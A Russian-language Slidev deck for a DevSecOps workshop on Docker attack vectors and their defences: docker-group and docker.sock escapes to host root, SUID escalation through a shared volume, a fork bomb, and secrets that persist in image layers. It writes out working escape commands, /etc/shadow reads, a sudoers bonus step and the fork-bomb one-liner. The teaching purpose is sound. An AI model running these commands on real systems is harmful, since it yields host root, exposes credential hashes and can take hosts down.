---
theme: seriph
title: Безопасность Docker — векторы атак и защита контейнеров
info: |
  ## Воркшоп Яндекс Практикум · DevSecOps
  4 реальные атаки на Docker + защита к каждой. Живые демо, вопросы залу, два квиза.
class: text-center
transition: slide-left
mdc: true
fonts:
  sans: Inter
  mono: Fira Code
---

# 🐳💥 Docker: векторы атак

### Ломаем контейнер — и чиним. Четыре отмычки к одному сейфу.

<div class="pt-6 opacity-80">

Воркшоп · DevSecOps · ~90 минут · 4 атаки · 5 упражнений · два квиза

</div>

<div class="abs-br m-6 text-sm opacity-60">
<kbd>→</kbd> начать · <kbd>o</kbd> обзор · <kbd>p</kbd> заметки докладчика
</div>

<!--
Привет залу. Это НЕ лекция — мы ломаем и чиним. Сегодня 4 разных вектора атаки,
но у всех один финал: root на хосте. Как в «11 друзей Оушена» — четыре способа
вскрыть один и тот же сейф. Правило: всё показанное — на УЧЕБНОЙ машине. На рабочей
это способ уволиться красиво.
-->

---
layout: center
---

# Как мы сегодня работаем

<v-clicks>

- 🙋 **Я показываю команду — вы угадываете результат.** Потом листаю к **реальному выводу** (снят на живой машине — не мокап).
- 💻 **Безопасное (🟢) повторяйте у себя** — выводы настоящие, сверьте.
- 😈 **Опасное (🔴: escape, fork-бомба, открытый сокет) — только смотрим.** Повторять на рабочей = резюме обновлять.
- 🛠️ **5 упражнений** в репозитории — каждую атаку вы проведёте **руками** (в breakout / дома).
- 🎟️ **Два квиза:** смешной на разогрев (сейчас) и финальный «что запомнили» (в конце).

</v-clicks>

<div v-click class="mt-6 text-xl">

> 💬 *«Containers do not contain»* — **Дэн Уолш**, Red Hat (2014). Весь воркшоп — доказательство этой фразы.

</div>

<!--
Задаём тон. Знаки безопасности объясняем сразу. Подчёркиваем: сегодня много hands-on.
Цитата Дэна Уолша (интеграция SELinux в Docker) — к ней вернёмся в финале.
-->

---
layout: center
class: text-center
---

# 🎉 Разминка: смешной квиз

## 👉 [devops-quiz-2c930.web.app](https://devops-quiz-2c930.web.app) — введите **PIN с экрана**

<div class="text-2xl mt-6 opacity-90">

Курс **«Docker Attack Vectors · Воркшоп»** → квиз **«Разминка 🎉»**

</div>

<div class="text-xl mt-3 opacity-80">

10 вопросов · 5 минут · оценок не ставим, будим зал

</div>

<!--
Ice-breaker. Запускаем квиз (Launch → PIN на проектор). Пока отвечают — болтаем.
Смотрим на разброс: если базу знают — идём быстрее по «Части 0».
-->

---
layout: section
---

# 🎯 Часть 0 — Один сейф на всех

Четыре атаки. Четыре разные отмычки. Но замок — один: **root на хосте**.

---

# 🗺️ Карта воркшопа: 4 отмычки к одному хосту

```mermaid {scale: 0.62}
graph LR
    A1["🚪 Группа docker"] --> HOST["🏰 ROOT НА ХОСТЕ"]
    A2["🔌 docker.sock"] --> HOST
    A3["🪪 SUID на общем томе"] --> HOST
    A4["💣 Fork-бомба"] --> DOS["💥 хост в отказе (DoS)"]
    A5["🔎 Разведка образов"] -.готовит.-> A1
    style HOST fill:#F44336,color:#fff
    style DOS fill:#FF9800,color:#fff
    style A5 fill:#9C27B0,color:#fff
```

<v-clicks>

- 🔑 Три из четырёх векторов дают **root на хосте**. Четвёртый (fork-бомба) — кладёт хост целиком.
- 🧠 Общий корень всех атак — один факт, который мы сейчас докажем одной командой.

</v-clicks>

<!--
Это карта дня. Возвращаемся к ней в итогах, отмечая пройденное. Интрига: почему
разные атаки ведут в одно место? Ответ — на следующем слайде (контейнер = root).
-->

---

# 🧪 Разминка-демо: контейнер по умолчанию = root · 🟢 повторите у себя

```bash
uname -a                        # ядро хоста
docker run --rm alpine uname -a # ядро в контейнере — совпадёт?
docker run --rm alpine id       # под кем бежит контейнер?
```

<v-click>

```text {1,3,5}
# хост:
Linux Zephyrus25 6.6.87.2-microsoft-standard-WSL2 ... x86_64 GNU/Linux
# контейнер (alpine) — то же ядро, отличается лишь hostname:
Linux f6fac4564bbe 6.6.87.2-microsoft-standard-WSL2 ... x86_64 Linux
# кто мы в контейнере:
uid=0(root) gid=0(root) groups=0(root),1(bin),...,10(wheel),...
```

</v-click>

<v-click>

> 🔓 Ядро **общее** (одна версия), а контейнер по умолчанию — **root (UID 0)**. И `user` namespace общий с хостом → этот UID 0 = **UID 0 хоста**. Вот почему все атаки ниже ведут к хостовому root.

</v-click>

<!--
Реальный вывод с этой машины (WSL2 усиливает: одинаковый -microsoft-standard-WSL2).
Ключевой тезис: контейнер = root, user ns общий → root контейнера = root хоста.
Это фундамент под все 4 вектора. Держите его в голове весь воркшоп.
-->

---
layout: section
---

# 🚪 Вектор 1 — Группа `docker` = root

Отмычка №1. Самая простая: три команды, без эксплойтов.

---

# 👥 Как люди попадают в группу `docker`

<div class="grid grid-cols-2 gap-6 mt-2">
<div>

**Почему добавляют**

<v-clicks>

- 😮‍💨 «Чтобы не писать `sudo` перед каждым `docker`»
- 🤖 CI/CD-раннеру «чтобы билдил образы»
- 📄 Документация Docker прямо предлагает `usermod -aG docker $USER`
- 👨‍💻 Новому разработчику «для удобства»

</v-clicks>

</div>
<div>

**Что это на самом деле даёт**

<v-clicks>

- 🔧 Полный доступ к Docker daemon (а он — root)
- 📂 Монтировать **любой** путь хоста в контейнер
- 🪪 Запускать `--privileged`
- 🟰 Фактически — **root без пароля**

</v-clicks>

</div>
</div>

<div v-click class="mt-4 text-lg">

> 🃏 Группа `docker` — это не «удобство». Это `sudo NOPASSWD: ALL` под другим именем.

</div>

<!--
Спросить: «Поднимите руку, кто сейчас в группе docker на рабочей машине». Обычно —
почти весь зал. Вот и первая уязвимость. Дальше докажем, что это root.
-->

---
layout: center
---

# 🙋 Вопрос залу

## Я в группе `docker`, но не root. Сколько команд мне нужно, чтобы прочитать `/etc/shadow` хоста?

<div v-click class="text-3xl mt-10">

👉 **Одна.**

</div>

<div v-click class="text-xl mt-6 opacity-80">

`docker run -it -v /:/host alpine chroot /host` — и мы в файловой системе хоста от root.

</div>

<!--
Пусть называют числа (5? 3? нужен эксплойт?). Ответ «одна команда» удивляет.
Показываю команду, спрашиваю «сработает?», листаю к выводу.
-->

---

# 💀 Демо · 🔴 только смотрим: побег через монтирование корня

```bash
# 1. монтируем весь хост внутрь и «переезжаем» в него
docker run -it --rm -v /:/host alpine chroot /host sh
cat /etc/shadow | head -3          # 🔥 хэши паролей хоста

# 2. пишем на хост — от имени root
docker run --rm -v /tmp:/tmp alpine sh -c "echo 'HACKED' > /tmp/pwned.txt"
ls -la /tmp/pwned.txt
```

<v-click>

```text {2-4,6}
# /etc/shadow хоста читается без пароля:
root:*:20305:0:99999:7:::
daemon:*:20305:0:99999:7:::
bin:*:20305:0:99999:7:::
# файл, созданный «из контейнера», принадлежит root — хотя мы обычный юзер:
-rw-r--r-- 1 root root 20 Jul 24 17:48 /tmp/pwned.txt
```

</v-click>

<div v-click class="mt-3 text-sm opacity-75">

🧊 Снятый вывод. На проде вместо `*` были бы реальные хэши. `root:root` на файле — потому что писал настоящий хостовый root.

</div>

<!--
Реальный вывод (WSL: * = locked-аккаунты, на боевом хосте были бы $6$-хэши).
Главное — сам факт: три команды, ноль эксплойтов, полный доступ. НЕ запускаем вживую.
-->

---

# 🔗 Почему это работает: цепочка

```mermaid {scale: 0.72}
graph LR
    U["👤 юзер в группе docker<br/>(не root)"] --> D["🐳 Docker daemon<br/>(работает от root)"]
    D --> V["📂 -v /:/host<br/>монтирует корень хоста"]
    V --> R["🔓 chroot /host<br/>= root на хосте"]
    style U fill:#2196F3,color:#fff
    style D fill:#FF9800,color:#fff
    style R fill:#F44336,color:#fff
```

<v-clicks>

- 🧩 Клиент `docker` бесправен, но **демон** всесилен. Кто говорит с демоном — командует от root.
- 🚫 Никакого «взлома» нет: это **штатная** возможность Docker. Проблема — в раздаче группы.

</v-clicks>

<!--
Демон — единая точка власти. Группа docker = право говорить с демоном = root.
Это тот же принцип, что вернётся в Векторе 2 (сокет — просто другой способ дойти до демона).
-->

---

# 🛡️ Защита: не раздавать root под видом группы

<v-clicks>

- 🔎 **Аудит:** `getent group docker` — это список тех, у кого фактически root. Документируйте группу как привилегию уровня `sudo`.
- 🧑‍🔧 **Rootless Docker** — демон работает от обычного пользователя, а не от root.
- 🐧 **Podman** — демонлесс + rootless по умолчанию, drop-in замена CLI (`alias docker=podman`).
- 🧬 **userns-remap** в `daemon.json` — root контейнера маппится в непривилегированный UID хоста:

</v-clicks>

<v-click>

```json
// /etc/docker/daemon.json → sudo systemctl restart docker
{ "userns-remap": "default" }
```

</v-click>

<div v-click class="mt-3 text-lg">

> 🔒 Первый замок сейфа: **не выдавать группу `docker` бездумно.** Она равна root.

</div>

<!--
Rootless/Podman — стратегический фикс. userns-remap встретим ещё раз в Векторе 3.
Мораль: доступ к демону = root, поэтому раздача группы = раздача root.
-->

---

# 🛠️ Практика 1 — Docker Group Escape · 7 мин

<div class="text-lg opacity-85 mb-3">

Файл: `exercises/01-docker-group-escape/README.md` · 🔴 только учебная VM / WSL2

</div>

<v-clicks>

1. 🔓 Прочитать `/etc/shadow` хоста через контейнер.
2. ✍️ Создать `/tmp/pwned.txt` на хосте — проверить владельца.
3. 😈 *(бонус)* Выдать себе `sudo` без пароля через `/etc/sudoers.d`, затем **убрать за собой**.
4. 🛡️ Включить `userns-remap`, повторить п.2 — файл теперь принадлежит UID 100000, а не root.

</v-clicks>

<div v-click class="mt-6 text-xl">

🙋 **Дебриф:** удалось получить root? Где в вашей инфре раздана группа `docker`?

</div>

<!--
7 минут. Подсказки в README. Кто застрял — пишет в чат. На дебрифе собрать 2-3 ответа:
насколько просто оказалось + где это встречается у них (CI-раннеры — классика).
-->

---
layout: section
---

# 🔌 Вектор 2 — Docker Socket Exposed

Отмычка №2. Тот же демон — только заходим через сокет.

---

# 🔌 Зачем вообще монтируют `docker.sock`

| Инструмент | Зачем ему сокет | Риск |
|------------|-----------------|:----:|
| 🏗️ Jenkins / GitLab Runner | собирать образы в CI | 🔴 |
| 🖥️ Portainer | веб-UI управления контейнерами | 🔴 |
| 🚦 Traefik | находить новые контейнеры-бэкенды | 🔴 |
| 🔄 Watchtower | авто-обновление контейнеров | 🔴 |

<v-clicks>

- 📎 `-v /var/run/docker.sock:/var/run/docker.sock` — самая частая строка в чужих `docker-compose.yml`.
- 🎯 Скомпрометировали такой контейнер → получили сокет → получили демон → **получили хост**.

</v-clicks>

<!--
Показать, что это не экзотика, а повседневность. Каждый из этих сервисов — точка входа.
Traefik/Watchtower особенно часто монтируют сокет «чтобы работало».
-->

---
layout: center
---

# 🙋 Вопрос залу

## Мы открыли Docker API на порт `2375` в интернет. Через сколько прилетит майнер?

<div v-click class="text-2xl mt-8 opacity-90">

Сначала назовите число: часы? дни? Реальность — **минуты.**

</div>

<div v-click class="text-lg mt-4 opacity-75">

Боты сканируют Shodan по запросу `port:2375 product:Docker` и запускают контейнер-майнер сами.

</div>

<!--
Мысленный эксперимент — ничего не открываем. Пусть назовут время. Реальность: сканеры
находят открытый 2375 за минуты. Дальше — цифры и кейс Tesla.
-->

---

# 💀 Демо · 🔴 только смотрим: сокет = ключи от королевства

```bash
# запускаем контейнер с примонтированным сокетом
docker run -it --rm -v /var/run/docker.sock:/var/run/docker.sock docker:cli sh
docker ps            # видим ВСЕ контейнеры хоста, включая чужие
```

<v-click>

```text {3,4}
CONTAINER ID   IMAGE                COMMAND         STATUS      NAMES
07419eb41501   docker:cli           "…"             Up 1 sec    our_attacker
a1b2c3d4e5f6   demo-web:latest      "/entrypoint"   Up 3 days   app-web-1
d840c8c8db04   postgres:16-alpine   "…"             Up 3 days   app-db-1     ← чужая БД
10aa3cdc3154   ci-runner:latest     "/runner"       Up 3 days   gitlab-runner
```

</v-click>

<v-click>

```bash
# CLI даже не нужен — сокет это HTTP API, хватает curl:
curl -s --unix-socket /var/run/docker.sock http://localhost/version
# {"Platform":{"Name":"Docker Engine - Community"},"Version":"28.5.1", ...}
```

</v-click>

<!--
Реальный вывод (имена контейнеров обобщены). Два поинта: (1) изнутри виден весь хост,
(2) даже без docker CLI сокет управляется через curl — потому убрать CLI из образа НЕ защита.
Отсюда один шаг до --privileged + chroot = root (как в Векторе 1).
-->

---

# 🚗 TCP 2375 наружу = подарок ботнету

```ini
# /etc/systemd/system/docker.service.d/override.conf  ← так делать НЕЛЬЗЯ
ExecStart=/usr/bin/dockerd -H fd:// -H tcp://0.0.0.0:2375
```

<v-clicks>

- 📡 Порт **2375** — Docker API **без TLS и без аутентификации**. Достучался — управляешь хостом.
- 📊 Анализ 2019: **>5000** открытых демонов в интернете, ~1400 — без всякой защиты. Отчёт Shodan 2023: **>6000**.
- 🤖 Червь (Trend Micro, 2019): скрейпит Shodan, `POST /containers/create` → XMR-майнер, и заражает следующих.
- 🚗 **Tesla, февраль 2018** (RedLock): незапароленная Kubernetes-консоль → AWS-креды → майнер `Stratum`, спрятанный за Cloudflare, с throttled CPU чтобы не спалиться.

</v-clicks>

<!--
Цифры и даты проверены (RedLock 2018; Trend Micro 2019; Shodan 5000/6000).
Кейс Tesla — хрестоматийный: открытый доступ → облачные креды → cryptojacking.
Спросить: «У кого в инфре может торчать 2375/2376?»
-->

---

# 🛡️ Защита: не раздать хост через сокет

<v-clicks>

- 🚫 **Не монтировать** `docker.sock` «чтобы билдить». Это root на хосте.
- 🧱 Нужен одному сервису (Traefik/Watchtower)? **socket-proxy** — read-only, whitelist эндпоинтов (`docker compose up` в упражнении 2).
- 🔒 Нужен удалённый доступ? Только **TLS mutual-auth** (`2376`) или **SSH-контекст**: `docker context create --docker host=ssh://user@host`.
- 🏗️ Сборка в CI без сокета — **Kaniko / Buildah / BuildKit**.
- 🔥 Файрвол: `2375/2376` **никогда** не смотрят в интернет. Проверьте `nmap` свои хосты.

</v-clicks>

<div v-click class="mt-3 text-lg">

> 🔒 Второй замок: между сервисом и демоном — **посредник с белым списком**, а не голый сокет.

</div>

<!--
socket-proxy — то, что студенты реально применят. Подчеркнуть: убрать CLI из образа
НЕ защита (см. curl-демо). Защищает только ограничение доступа к самому сокету.
-->

---

# 🛠️ Практика 2 — Docker Socket Escape · 6 мин

<div class="text-lg opacity-85 mb-3">

Файл: `exercises/02-docker-socket/README.md` · 🔴 только учебная VM / WSL2

</div>

<v-clicks>

1. 🔎 Запустить контейнер с сокетом, изнутри вывести `docker ps` / `docker images` хоста.
2. 😈 Запустить `--privileged`-контейнер и `chroot` в корень хоста → доказать root.
3. 🌐 Повторить листинг **через `curl --unix-socket`** — без Docker CLI.
4. 🛡️ Поднять **socket-proxy** и убедиться: чтение работает, а `POST /containers/create` → 403.

</v-clicks>

<div v-click class="mt-6 text-xl">

🙋 **Дебриф:** какие сервисы у вас монтируют сокет? Есть ли где-то открытый 2375?

</div>

<!--
6 минут. Ключевой инсайт п.3: сокет = API, CLI не обязателен. п.4 показывает рабочую защиту.
-->

---
layout: center
---

# ☕ Перерыв — 10 минут

## Две отмычки позади. Обе дали root.

<div class="text-xl mt-6 opacity-80">

Возвращаемся к SUID-эскалации и fork-бомбе. Налейте чай 🍵

</div>

<!--
Перерыв. Напомнить время возврата. После перерыва — Вектор 3 (SUID), более «хитрый».
-->

---
layout: section
---

# 🪪 Вектор 3 — SUID Escalation

Отмычка №3. Контейнер оставляет на общем томе «золотой ключик».

---

# 🔐 Что такое SUID-бит

Программа с SUID запускается с правами **владельца файла**, а не того, кто её вызвал.

```bash
ls -la /usr/bin/passwd
# -rwsr-xr-x 1 root root ... /usr/bin/passwd
#    ^ буква 's' вместо 'x' = SUID. Поэтому обычный юзер может сменить свой пароль
#      (т.е. записать в /etc/shadow, доступный только root).
```

<v-clicks>

- 🪪 SUID работает на уровне **файловой системы** — не зависит от Linux capabilities.
- 🔢 В числах: `chmod 4755` = SUID (`4000`) + `rwxr-xr-x` (`755`).
- 🎯 Идея атаки: контейнер (**root!**) кладёт на **общий том** SUID-бинарь, владелец — root.

</v-clicks>

<!--
passwd — понятный всем пример SUID: обычный юзер пишет в root-only /etc/shadow.
Подчеркнуть: SUID не зависит от caps — работает даже в урезанном контейнере.
-->

---

# 🔗 Цепочка SUID-атаки

```mermaid {scale: 0.66}
graph LR
    C["🐳 контейнер = root<br/>(UID 0)"] --> F["🪪 кладёт SUID-бинарь<br/>на общий том -v /tmp:/persist"]
    F --> O["📂 файл на хосте<br/>владелец root, бит SUID"]
    O --> H["👤 юзер хоста запускает<br/>→ setuid(0) → root"]
    style C fill:#FF9800,color:#fff
    style H fill:#F44336,color:#fff
```

<v-click>

> 🧩 Работает потому, что **`user` namespace общий** (Часть 0): UID 0 контейнера = UID 0 хоста. Значит файл, созданный контейнерным root, реально принадлежит **хостовому root**.

</v-click>

<!--
Callback к разминке: user ns общий → контейнерный root = хостовый root → SUID-файл
принадлежит настоящему root → любой юзер хоста через него становится root.
-->

---
layout: center
---

# 🙋 Вопрос залу

## Контейнер урезан: половина capabilities отобрана. Помешает ли это SUID-атаке?

<div v-click class="text-2xl mt-10">

👉 **Нет.** SUID живёт в файловой системе и не зависит от capabilities.

</div>

<!--
Ловушка: многие думают, что cap-drop спасает от всего. SUID — контрпример:
это свойство файла, а не процесса. Дальше — демо, где мы реально получаем root.
-->

---

# 💀 Демо · 🔴 только смотрим: SUID → root на хосте

```bash
docker build -t suid-demo exercises/03-suid-escalation
docker run --rm -v /tmp:/persist suid-demo   # контейнер кладёт бинарь на хост
ls -la /tmp/rootshell
/tmp/rootshell                                # запускает обычный юзер
```

<v-click>

```text {2,5,7}
# бинарь на хосте: 's' = SUID, владелец root:
-rwsr-xr-x 1 root root 16272 Jul 24 17:48 /tmp/rootshell
# запускаем от creed (uid=1000), а внутри:
[*] real uid=1000  effective uid=0
[*] after setuid(0): uid=0  euid=0
# id / whoami:
uid=0(root) gid=0(root) ...   →   whoami: root
```

</v-click>

<div v-click class="mt-2 text-sm opacity-75">

🧊 Снятый вывод. Обычный пользователь `creed` стал **root на хосте** — через файл, оставленный контейнером.

</div>

<!--
Реальный вывод с этой машины. Кульминация вектора: creed (не root) → root.
Файл оставил контейнер. НЕ запускаем вживую (это настоящий root-шелл на диске).
-->

---

# 🛡️ Защита от SUID-эскалации

<v-clicks>

- 🧬 **`userns-remap`** — прямой фикс: root контейнера маппится в UID **100000**, и файл принадлежит уже не хостовому root. Запуск не даёт root.
- 🧷 **`nosuid`** на монтировании общего тома — ядро игнорирует SUID-бит на этой ФС, кем бы ни был владелец.
- 👤 **non-root `USER`** в Dockerfile + `--user 1000` — контейнер не root, класть root-файлы нечем.
- 🧹 Вычистить SUID из образов: `find / -perm -4000 -type f` → `chmod -s`; база `distroless`/`scratch`.

</v-clicks>

<v-click>

> ⚠️ **`--no-new-privileges` — НЕ фикс этого вектора.** Он гасит SUID **внутри** контейнера, но не мешает юзеру хоста запустить уже разложенный файл. Частая ошибка методичек.

</v-click>

<!--
ВАЖНО: проверено вживую — no-new-privileges на контейнере-диверсанте НЕ спасает хост
(файл всё равно даёт root). Прямые фиксы: userns-remap (владелец 100000) и nosuid.
UID именно 100000 (база /etc/subuid), НЕ 165536 — 165536 это размер диапазона.
-->

---

# 🛠️ Практика 3 — SUID Escalation · 6 мин

<div class="text-lg opacity-85 mb-3">

Файл: `exercises/03-suid-escalation/README.md` · 🔴 только учебная VM / WSL2

</div>

<v-clicks>

1. 🏗️ Собрать `suid-demo`, изучить `rootshell.c` + `root.sh`.
2. 😈 Провести атаку: получить root через `/tmp/rootshell`, затем убрать за собой.
3. 🛡️ Включить `userns-remap`, повторить — владелец файла станет **100000**, атака мертва.
4. 🧷 *(бонус)* Смонтировать том с `nosuid` и убедиться, что SUID-бит игнорируется.

</v-clicks>

<div v-click class="mt-6 text-xl">

🙋 **Дебриф:** помог ли `userns-remap`? Используете ли вы non-root `USER` в своих Dockerfile?

</div>

<!--
6 минут. Задание 3 требует рестарта docker daemon — предупредить, что это ломает
запущенные контейнеры. На дебрифе: чем userns-remap отличается от no-new-privileges.
-->

---
layout: section
---

# 💣 Вектор 4 — Fork Bomb (DoS)

Отмычка №4 — другого типа. Не даёт root, но кладёт **весь** хост.

---

# 💣 Что за каша из символов

```bash
:(){ :|:& };:
```

<v-click>

Тот же код читаемыми именами:

```bash
bomb() { bomb | bomb & }   # функция запускает ДВЕ свои копии в фоне
bomb                       # первый вызов запускает лавину
```

</v-click>

<v-clicks>

- `:` — допустимое **имя функции** в bash; `()` — что это функция.
- `{ :|:& }` — тело: `:` зовёт себя, `|:` через пайп поднимает **вторую** копию, `&` — обе в фон.
- `;:` — закрыли функцию и **запустили** её. Дальше — экспонента.

</v-clicks>

<!--
Сначала снимаем «магию»: показываем bomb(){ bomb|bomb & }. Когда зал понял ЛОГИКУ
(функция плодит две свои копии) — криптозапись перестаёт пугать.
-->

---
layout: center
---

# 🙋 Вопрос залу

## Контейнер без лимитов запускает fork-бомбу. Сколько процессов он наплодит?

<div v-click class="text-2xl mt-8">

👉 Пока не кончится **общий** пул PID хоста — а это **4 194 304** (~4 млн).

</div>

<div v-click class="text-xl mt-4 opacity-80">

`1 → 2 → 4 → 8 → …` К 20-й «итерации» — уже ~1 000 000 процессов. Хост колом за секунды.

</div>

<!--
Пусть подумают, что DoS возможен из обычного контейнера. Да: ресурсы по умолчанию
НЕ ограничены. Число pid_max=4194304 — реальное, с этой машины.
-->

---

# 🧪 Демо: лимит держит хвост · 🟢 механизм безопасен

```bash
docker run --rm --pids-limit 30 alpine cat /sys/fs/cgroup/pids.max   # с лимитом
docker run --rm            alpine cat /sys/fs/cgroup/pids.max         # без лимита
cat /proc/sys/kernel/pid_max                                         # общий пул хоста
```

<v-click>

```text {1,3,5}
# --pids-limit 30 → cgroup жёстко режет:
30
# без лимита → тянется из хостового пула:
23985
# общий пул PID на весь хост (его и выедает fork-бомба без лимита):
4194304
```

</v-click>

<v-click>

> 🧯 С `--pids-limit 30` контейнер упирается в потолок 30 — fork-бомба **не вредит хосту** (load average ровный). Без лимита он ест общий пул на **4 млн** PID, и хост не может даже `ps`/`kill`.

</v-click>

<!--
Реальные числа (с этой машины): pids.max=30 с флагом, 23985 без, pid_max=4194304.
Fork-бомбу БЕЗ лимита НЕ запускаем — в WSL2 вешает весь дистрибутив. С лимитом — контейнер
упирается в 30, хост жив. Механизм (чтение pids.max) безопасен, повторите.
-->

---

# 🧯 Лимиты ресурсов = защита от DoS

```bash
docker run -d \
  --pids-limit=100 \    # 👈 максимум процессов — fork-бомба упрётся
  --memory=256m \       # OOM-killer прибьёт прожорливого
  --cpus=0.5 \          # не больше половины ядра
  myapp
```

<v-clicks>

- 🔢 *Какой `--pids-limit`?* — сколько реально нужно сервису + запас. Для большинства **100–512** с головой.
- 🐳 **Compose:** `pids_limit:` + `deploy.resources.limits` (cpus/memory).
- ☸️ **Kubernetes:** `resources.limits` в **каждом** контейнере; лимит PID — на уровне kubelet (`--pod-max-pids`) или `LimitRange`.
- 🧰 Дефолтные лимиты на весь демон — `default-ulimits` в `daemon.json`.

</v-clicks>

<div v-click class="mt-2 text-lg">

> 🔒 Замок №4: **ни один контейнер без лимитов.** Соседи не должны падать из-за одного.

</div>

<!--
pids-limit 100-512 — практический ответ. Мост в K8s (resources.limits) — студенты туда идут.
Подчеркнуть: PID-лимит в k8s задаётся не в Pod-манифесте, а на kubelet/LimitRange.
-->

---

# 🛠️ Практика 4 — Fork Bomb · 5 мин

<div class="text-lg opacity-85 mb-3">

Файл: `exercises/04-fork-bomb/README.md` · 🟡 запуск **только** с `--pids-limit`

</div>

<v-clicks>

1. 🏗️ Собрать `forkbomb`.
2. 🧯 Запустить с `--pids-limit 30 --memory 64m --cpus 0.25` — убедиться, что хост жив.
3. 🔬 Прогнать таблицу комбинаций лимитов, записать наблюдения (**без лимитов — НЕ делать!**).
4. 🐳 *(бонус)* Описать те же лимиты в `docker-compose.yml` и в Kubernetes-манифесте.

</v-clicks>

<div v-click class="mt-6 text-xl">

🙋 **Дебриф:** какой `--pids-limit` вы поставите своему сервису — и почему именно столько?

</div>

<!--
5 минут. Категорически: без лимитов не запускать (WSL2 повесит дистрибутив).
На дебрифе — обсудить выбор pids-limit под конкретный сервис.
-->

---
layout: section
---

# 🔎 Вектор 5 (бонус) — Разведка образов

Что делает атакующий **до** атаки: читает ваши образы.

---
layout: center
---

# 🙋 Вопрос-ловушка

## В Dockerfile я добавил секрет, а потом `RUN rm` его удалил. Секрет исчез из образа?

<div v-click class="text-3xl mt-10">

👉 **Нет.** Слои неизменяемы: `rm` создаёт новый слой поверх, старый остаётся.

</div>

<!--
Классическое заблуждение. RUN rm НЕ удаляет из образа — только маскирует в финальной ФС.
Секрет остаётся и в слое, и в истории. Сейчас докажем.
-->

---

# 🧪 Демо: «удалённый» секрет никуда не делся · 🟢 повторите

```bash
docker build -t leaky-app -f exercises/05-image-recon/Dockerfile.leaky .
docker history --no-trunc leaky-app | grep DB_PASSWORD   # секрет в истории образа
docker run --rm leaky-app ls /credentials.txt            # а в финальной ФС его «нет»
```

<v-click>

```text {2,4}
# docker history — секрет ПЛЕЙНТЕКСТОМ (хотя потом был RUN rm):
echo "DB_PASSWORD=SuperSecret123!"
# в финальной файловой системе файла нет:
ls: /credentials.txt: No such file or directory
```

</v-click>

<v-clicks>

- 🕳️ Секрет остаётся в **слое 1** (его достанут `dive` / `docker save` + `tar`) и в **истории** (виден выше).
- 🔎 `dive leaky-app` — интерактивно показывает, в каком слое появился и «исчез» файл.

</v-clicks>

<!--
Реальный вывод: docker history выдаёт секрет открытым текстом. Это то, что видит
атакующий, скачав ваш образ. RUN rm — иллюзия удаления.
-->

---

# 🧰 Trivy и секреты — важный нюанс

```bash
trivy image --scanners secret leaky-app       # удалённый секрет НЕ найдёт
trivy image --scanners secret secret-survives # секрет в финальном образе — найдёт
```

<v-click>

```text {1,3-4}
leaky-app        Secrets: -          # секрет-сканер смотрит ФИНАЛЬНУЮ ФС, там файла нет
# а вот секрет, доживший до финального образа, Trivy ловит и указывает слой:
CRITICAL: GitHub (github-pat)
 /app/.env:1  (added by 'RUN ... > /app/.env')
```

</v-click>

<v-clicks>

- 🎯 Trivy `--scanners secret` ловит секреты в **финальной** ФС — и даже показывает, каким слоем добавлены.
- 🕳️ Секрет, «удалённый» через `RUN rm`, Trivy **пропустит** — тут нужен `dive` / скан истории.
- 🧠 Вывод: один инструмент не закрывает всё. Слои надо смотреть отдельно.

</v-clicks>

<!--
Проверено вживую: Trivy НЕ нашёл удалённый секрет leaky-app (сканирует финальную ФС),
но поймал секрет в /app/.env с атрибуцией к RUN-слою. Честный нюанс — учит не доверять
одному сканеру. Это то, чего нет в исходных методичках.
-->

---

# 🛡️ Защита образов: секреты, подпись, подмена

<div class="grid grid-cols-2 gap-6 mt-1">
<div>

**Секреты**

<v-clicks>

- 🔐 Только `--mount=type=secret` (BuildKit) — секрет не попадает в слой.
- 🧱 Multi-stage build — мусор и секреты остаются на build-стадии.
- 🙈 `.dockerignore` — не тащить `.env`, `.git`, ключи в контекст.
- 🔁 Уже утёк? **Ротировать**, а не «удалять слой» — он уже в реестре.

</v-clicks>

</div>
<div>

**Подмена образа (poisoning)**

<v-clicks>

- 🦠 Docker Hub, 2018: аккаунт **`docker123321`**, 17 бэкдор-образов, **5 млн+** pull'ов, ~$90k Monero.
- 🏷️ Пинуйте по **digest** `@sha256:…`, не по `latest` (он перезаписываем).
- ✍️ **cosign verify** (Sigstore) перед запуском.
- 🔁 Регулярный **rescan** реестра — вчера чистый образ сегодня с CVE.

</v-clicks>

</div>
</div>

<!--
Цифры docker123321 проверены (17 образов, 5M pulls, 544.74 XMR ≈ $90k, Fortinet 2018).
cosign — современная замена Docker Content Trust/Notary v1. digest pin — то, что применимо в их CI.
-->

---
layout: section
---

# 🧩 Итоги

Один сейф, четыре отмычки, и замок к каждой.

---

# 🔑 Общий корень всех атак

```mermaid {scale: 0.6}
graph TB
    ROOT["🧩 Контейнер по умолчанию = root (UID 0)<br/>+ общий user namespace<br/>= root контейнера ≡ root хоста"]
    ROOT --> V1["🚪 группа docker<br/>→ говорит с демоном"]
    ROOT --> V2["🔌 docker.sock<br/>→ говорит с демоном"]
    ROOT --> V3["🪪 SUID на общем томе<br/>→ файл owned by root"]
    ROOT --> V4["💣 нет лимитов<br/>→ ест общий пул хоста"]
    style ROOT fill:#F44336,color:#fff
```

<v-click>

> 🧠 Векторы разные, а причина одна: контейнер слишком силён по умолчанию, а его граница живёт в **ядре хоста**, не в CLI. Свежий пример побега — **CVE-2024-21626 «Leaky Vessels»** (runc, 31 января 2024, CVSS 8.6, фикс `runc 1.1.12`): даже «правильный» контейнер безопасен ровно настолько, насколько пропатчено ядро/runc.

</v-click>

<!--
Синтез: все 4 вектора растут из одного факта (контейнер=root, общий user ns).
Leaky Vessels — доказательство, что даже без наших ошибок ядро/runc остаются общей
поверхностью атаки. Дата и версия проверены.
-->

---

# ✅ Чек-лист: вектор → замок

| Вектор атаки | Замок (защита) |
|-------------|----------------|
| 🚪 Группа `docker` = root | Rootless / Podman, не раздавать группу, `userns-remap` |
| 🔌 Docker socket exposed | Не монтировать, socket-proxy, TLS 2376 / SSH-context |
| 🪪 SUID на общем томе | `userns-remap`, `nosuid`-mount, non-root `USER` |
| 💣 Fork bomb / DoS | `--pids-limit`, `--memory`, `--cpus` |
| 🔎 Секрет в слоях | `--mount=type=secret`, multi-stage, ротация |
| 🎭 Подмена образа | digest-pin, `cosign verify`, rescan |

<div v-click class="mt-4 text-center text-xl">

🖨️ Экспортируйте этот слайд в PDF и повесьте над CI.

</div>

<!--
Итоговый вынос. Каждый замок мы сегодня потрогали руками. Предложить студентам
пройтись по их docker-compose/Dockerfile прямо сейчас и отметить незакрытые замки.
-->

---

# 🔒 Хороший сейф — это не одна дверь

```mermaid {scale: 0.7}
graph LR
    A["🎯 атака"] --> L1["🔒 не раздавать группу"]
